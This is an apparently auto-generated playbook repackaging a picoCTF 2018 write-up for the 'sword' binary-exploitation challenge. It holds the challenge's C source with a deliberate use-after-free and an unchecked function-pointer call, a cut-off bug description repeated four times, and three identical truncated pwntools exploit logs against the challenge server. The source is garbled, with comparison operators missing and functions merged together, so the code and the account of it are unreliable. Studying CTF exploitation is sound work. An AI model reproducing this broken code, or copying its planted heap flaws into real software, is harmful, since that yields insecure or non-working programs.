# sword

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42659FDEB7E3D972`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/sword.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/sword.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

The provided program allows us to perform various operations related to swords. From inspecting the source, we can find several bugs in the implementation. First, we see that sword_s is a structure representing a sword, and in the current implementation is always allocated on the heap. It contains a sword_name pointer, which also points to data allocated on the heap. However, in one case we can cause the pointer to the sword_s structure to be freed without freeing the sword_name, and without resetting the sword_lists[slot] to default: In addition, we see that equip_sword() will execute its logic without making sure that sword_lists[slot_1].is_used. We will use both bugs in order to spawn a s

## Concept

The provided program allows us to perform various operations related to swords. From inspecting the source, we can find several bugs in the implementation. First, we see that sword_s is a structure representing a sword, and in the current implementation is always allocated on the heap. It contains a sword_name pointer, which also points to data allocated on the heap. However, in one case we can cause the pointer to the sword_s structure to be freed without freeing the sword_name, and without resetting the sword_lists[slot] to default: In addition, we see that equip_sword() will execute its logic without making sure that sword_lists[slot_1].is_used. We will use both bugs in order to spawn a s

## Objective

Reproduce the documented solution for sword and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python, pwntools

## Phases

### analysis: Description:

Can you spawn a shell and get the flag?

```c
#include 
#include 
#include 
#include 
#include 

#define MAX_SWORD_NUM			6
#define READ_INT_BUF_LEN		32
#define MAX_SWORD_LEN			0x100
#define FORGE_TIME			2
#define ALARM_TIME			30

struct sword_s {
	int name_len;
	int weight;
	
	char *sword_name;
	void (*use_sword)(char *ptr);
	int is_hardened;
};

struct sword_list_s {
	int is_used;
	struct sword_s *sword;
};

struct sword_list_s sword_lists[MAX_SWORD_NUM];

void show_menu() {
	printf("/* Welcome! */\n"
		   "1. Forge a sword.\n"
		   "2. Synthesise two sword.\n"
		   "3. Show a sword.\n"
		   "4. Destroy a sword.\n"
		   "5. Harden a sword.\n"
		   "6. Equip a sword.\n"
		   "7. Quit.\n");
}

void free_sword() {
	int slot;
	printf("What's the index of the sword?\n");
	slot = get_int();
	if (slot = MAX_SWORD_NUM ||
		!sword_lists[slot].is_used) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	sword_lists[slot].is_used = 0;
	char *name = sword_lists[slot].sword->sword_name;

	free(sword_lists[slot].sword);
	free(name);
}

int get_int(void) {
	char str[READ_INT_BUF_LEN];
	char ch;
	int i;

	for (i = 0; (read(STDIN_FILENO, &ch, 1), ch) != '\n' &&
		i = MAX_SWORD_NUM ||
		!sword_lists[slot].is_used) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	if (sword_lists[slot].is_used == 0) {
		printf("Haha!!! There is a hacker!!\n");
		exit(-1);
	}

	printf("The weight is %u\n",
		(unsigned int)sword_lists[slot].sword->weight);
	printf("The name is %s\n", sword_lists[slot].sword->sword_name);
}

void hoo(char *name) {
	printf("I use sword %s..... It's so cooool!\n", name);
}

void harden_sword() {
	int slot;
	printf("What's the index of the sword?\n");
	slot = get_int();
	if (slot = MAX_SWORD_NUM ||
		!sword_lists[slot].is_used) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	if (sword_lists[slot].sword->is_hardened) {
		printf("This sword is already hardened!\n");
		return;
	}

	printf("What's the length of the sword name?\n");
	
	/* Get name_len. */
	int len = get_int();
	if (len  MAX_SWORD_LEN) {
		printf("The name is too long.\n");
		free(sword_lists[slot].sword);
		return;
	}

	sword_lists[slot].sword->name_len = len;

	/* Get sword name. */
	sword_lists[slot].sword->sword_name = malloc(len + 1);

	if (!sword_lists[slot].sword->sword_name) {
	        puts("malloc() returned NULL. Out of Memory\n");
		exit(-1);
	}
	
	printf("Plz input the sword name.\n");

	char ch;
	int i;
	for (i = 0; (read(STDIN_FILENO, &ch, 1), ch) != '\n' &&
		i sword_name[i] = ch;
	}
	sword_lists[slot].sword->sword_name[i] = '\x00';

	/* Get sword weight. */
	printf("What's the weight of the sword?\n");
	int weight = get_int();
	
	printf("OK....Plz wait for forging the sword..........\n");
	sleep((weight + 1) * 10000000);

	sword_lists[slot].sword->weight = weight;
	sword_lists[slot].sword->use_sword = hoo;
	sword_lists[slot].sword->is_hardened = 1;
}

void equip_sword() {
	int slot;
	printf("What's the index of the sword?\n");
	slot = get_int();
	if (slot = MAX_SWORD_NUM ||
		!sword_lists[slot].sword) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	/* Apparently there should be system('/bin/sh'). */
	(sword_lists[slot].sword->use_sword)(sword_lists[slot].sword->sword_name);
}

/* Vuln. */
void synthe_sword() {
	int slot_1, slot_2;
	printf("What's the index of the first sword?\n");
	slot_1 = get_int();
	if (slot_1 = MAX_SWORD_NUM ||
		!sword_lists[slot_1].is_used) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	printf("What's the index of the second sword?\n");
	slot_2 = get_int();
	if (slot_2 = MAX_SWORD_NUM ||
		!sword_lists[slot_2].is_used) {
		printf("I don't trust your number!!!!\n");
		exit(-1);
	}

	printf("OK.... Forge two swords now!!\n");
	struct sword_list_s sword1_list = sword_lists[slot_1];
	struct sword_list_s sword2_list = sword_lists[slot_2];

	/* Two swords are lost. */
	sword1_list.is_used = sword2_list.is_used = 0;

	sleep(FORGE_TIME);

	/* Combinne two names together. */
	sword2_list.sword->sword_name = realloc(sword2_list.sword->sword_name,
		sword1_list.sword->name_len + sword2_list.sword->name_len + 1);
	if (!sword2_list.sword->sword_name) {
		exit(-1);
	}

	memcpy(sword2_list.sword->sword_name + sword2_list.sword->name_len,
		sword1_list.sword->sword_name, sword1_list.sword->name_len);

	sword2_list.sword->name_len += sword1_list.sword->name_len;
	
	/* New sword is created. */
	sword2_list.is
```

### exploitation: Solution:

The provided program allows us to perform various operations related to swords. From inspecting the source, we can find several bugs in the implementation. First, we see that sword_s is a structure representing a sword, and in the current implementation is always allocated on the heap. It contains a sword_name pointer, which also points to data allocated on the heap. However, in one case we can cause the pointer to the sword_s structure to be freed without freeing the sword_name, and without res

```c
void harden_sword() {
...
	if (len > MAX_SWORD_LEN) {
		printf("The name is too long.\n");
		free(sword_lists[slot].sword);
		return;
	}
...
}
```

**Expected:** root@kali:/media/sf_CTFs/pico/sword# python exploit.py
[*] '/media/sf_CTFs/pico/sword/sword'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    RPATH:    './'
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to 2018shell3.picoctf.com on port 44116: Done
[*] Forged sword: 0
[*] Forged sword: 1
[*] Forged sword: 2
[*] Forged sword: 3
[*] Sword #0 pseudo-freed
[*] Sword #1 hardened with name '0800000000000000602060000000000000000000000000000000000000000000' (length: 32, weight: -1)
[*] Forged sword: 0
[*] Forged sword: 1
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/swor

### exploitation: Solution: (command 2)

The provided program allows us to perform various operations related to swords. From inspecting the source, we can find several bugs in the implementation. First, we see that sword_s is a structure representing a sword, and in the current implementation is always allocated on the heap. It contains a sword_name pointer, which also points to data allocated on the heap. However, in one case we can cause the pointer to the sword_s structure to be freed without freeing the sword_name, and without res

```c
struct sword_list_s {
	int is_used;
	struct sword_s *sword;
};

struct sword_list_s sword_lists[MAX_SWORD_NUM];
```

**Expected:** root@kali:/media/sf_CTFs/pico/sword# python exploit.py
[*] '/media/sf_CTFs/pico/sword/sword'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    RPATH:    './'
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to 2018shell3.picoctf.com on port 44116: Done
[*] Forged sword: 0
[*] Forged sword: 1
[*] Forged sword: 2
[*] Forged sword: 3
[*] Sword #0 pseudo-freed
[*] Sword #1 hardened with name '0800000000000000602060000000000000000000000000000000000000000000' (length: 32, weight: -1)
[*] Forged sword: 0
[*] Forged sword: 1
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/swor

### exploitation: Solution: (command 3)

The provided program allows us to perform various operations related to swords. From inspecting the source, we can find several bugs in the implementation. First, we see that sword_s is a structure representing a sword, and in the current implementation is always allocated on the heap. It contains a sword_name pointer, which also points to data allocated on the heap. However, in one case we can cause the pointer to the sword_s structure to be freed without freeing the sword_name, and without res

```c
printf("What's the length of the sword name?\n");
	
	/* Get name_len. */
	int len = get_int();
	if (len  MAX_SWORD_LEN) {
		printf("The name is too long.\n");
		free(sword_lists[slot].sword);
		return;
	}

	sword_lists[slot].sword->name_len = len;

	/* Get sword name. */
	sword_lists[slot].sword->sword_name = malloc(len + 1);
```

**Expected:** root@kali:/media/sf_CTFs/pico/sword# python exploit.py
[*] '/media/sf_CTFs/pico/sword/sword'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    RPATH:    './'
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Opening connection to 2018shell3.picoctf.com on port 44116: Done
[*] Forged sword: 0
[*] Forged sword: 1
[*] Forged sword: 2
[*] Forged sword: 3
[*] Sword #0 pseudo-freed
[*] Sword #1 hardened with name '0800000000000000602060000000000000000000000000000000000000000000' (length: 32, weight: -1)
[*] Forged sword: 0
[*] Forged sword: 1
[*] '/media/sf_CTFs/pico/sword/libc.so.6'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/sword'
[*] '/media/sf_CTFs/pico/sword/swor

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/sword.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/sword.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
